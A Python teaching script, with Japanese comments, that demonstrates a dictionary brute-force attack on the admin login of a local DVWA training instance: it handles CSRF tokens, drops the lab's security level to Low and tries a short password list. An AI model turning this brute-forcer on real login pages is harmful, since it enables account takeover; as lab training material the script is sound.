"""
DVWA Brute Force (Low) の総当たり攻撃デモ。

標準ライブラリのみで書かれているので、Dockerの公式pythonイメージで
そのまま実行できます(pip installなど追加のセットアップは不要)。

実行方法は handson/README.md を参照してください。
"""

import http.cookiejar
import re
import urllib.error
import urllib.parse
import urllib.request

BASE_URL = "http://host.docker.internal:4280"
TARGET_USER = "admin"

# 実際にはもっと大きな辞書(rockyou.txt など)を使いますが、
# デモ用にごく短いリストにしています。
WORDLIST = ["123456", "letmein", "qwerty", "password", "admin123"]

cookie_jar = http.cookiejar.CookieJar()
opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cookie_jar))

TOKEN_RE = re.compile(r"name='user_token' value='([0-9a-f]+)'")


def fetch_login_token():
    with opener.open(f"{BASE_URL}/login.php") as res:
        body = res.read().decode()
    match = TOKEN_RE.search(body)
    if not match:
        raise RuntimeError("CSRFトークンが取得できませんでした。DVWAが起動しているか確認してください。")
    return match.group(1)


def login(username, password):
    token = fetch_login_token()
    data = urllib.parse.urlencode(
        {
            "username": username,
            "password": password,
            "Login": "Login",
            "user_token": token,
        }
    ).encode()
    opener.open(f"{BASE_URL}/login.php", data=data)


def set_security_level_low():
    # このスクリプト用のセッションは、ブラウザで設定したSecurity Levelとは別物なので、
    # ここでも明示的に Low に設定する(未設定だとデフォルトの Impossible のまま)。
    with opener.open(f"{BASE_URL}/security.php") as res:
        body = res.read().decode()
    token = TOKEN_RE.search(body).group(1)
    data = urllib.parse.urlencode(
        {"security": "low", "seclev_submit": "Submit", "user_token": token}
    ).encode()
    opener.open(f"{BASE_URL}/security.php", data=data)


def try_password(username, password):
    query = urllib.parse.urlencode(
        {"username": username, "password": password, "Login": "Login"}
    )
    with opener.open(f"{BASE_URL}/vulnerabilities/brute/index.php?{query}") as res:
        body = res.read().decode()
    return "incorrect" not in body


def main():
    print("[*] admin/password でログインし、セッションを確立します...")
    login("admin", "password")

    print("[*] このスクリプトのセッションを Security Level: Low に設定します...")
    set_security_level_low()

    print(f"[*] ユーザー '{TARGET_USER}' のパスワードを総当たりで探索します...")
    for candidate in WORDLIST:
        print(f"    試行中: {candidate}")
        if try_password(TARGET_USER, candidate):
            print(f"[+] 発見: {candidate}")
            break
    else:
        print("[-] ワードリスト内には見つかりませんでした。")


if __name__ == "__main__":
    try:
        main()
    except urllib.error.URLError as exc:
        print(f"[!] DVWAに接続できませんでした: {exc}")
        print("    'docker compose up -d' でDVWAが起動しているか確認してください。")
